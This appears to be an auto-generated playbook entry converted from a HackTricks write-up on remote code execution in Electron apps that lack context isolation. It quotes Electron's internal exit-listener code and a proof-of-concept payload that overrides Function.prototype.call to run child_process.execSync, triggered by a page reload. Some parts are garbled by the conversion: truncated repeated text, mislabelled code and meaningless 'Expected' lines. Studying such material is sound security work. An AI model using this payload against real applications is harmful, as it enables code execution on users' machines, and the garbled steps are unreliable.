---
id: challenge-electron-contextisolation-rce-via-electron-internal-code-2c8094
name: Electron contextIsolation RCE via Electron internal code
description: Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41 "exit" event listener is always set by the internal code when de page loading is started. This event is emitted just before navigation: {% embed url="https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36" %} https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/bin/events.js#L156-L231 -- No longer exists Then it goes here: Where "self" is Node's process object: The process object has a references to
category: misc
triggers: [electron contextisolation rce via electron internal code, general, unknown, electron, contextisolation, rce, internal, code]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-e4ebd88ad0f1
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Electron contextIsolation RCE via Electron internal code

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-e4ebd88ad0f1.json` (`TECH-C766E2648397CA35`)
**Source validation:** `imported`

## When to use

- Electron contextIsolation RCE via Electron internal code
- general
- Unknown

## Steps

### 1. Example 1

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41 "exit" event listener is always set by the internal code when de page loading is started. This event is emitted just before navigation: {% embed url="https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36" %} https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/bin/events.js#L156-L231 -- No longer exi

```bash
process.on('exit', function (){
    for (let p in cachedArchives) {
        if (!hasProp.call(cachedArchives, p)) continue
        cachedArchives[p].destroy()
    }
})
```

**Expected:** process.mainModule.require

### 2. Example 1 (command 2)

Example from https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41 "exit" event listener is always set by the internal code when de page loading is started. This event is emitted just before navigation: {% embed url="https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36" %} https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/bin/events.js#L156-L231 -- No longer exi Documented artifact: Function.prototype.call = function(process){ process.mainModule.require('child_process').execSync('calc'); } location.reload();//Trigger the "exit" event

**Expected:** process.mainModule.require

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
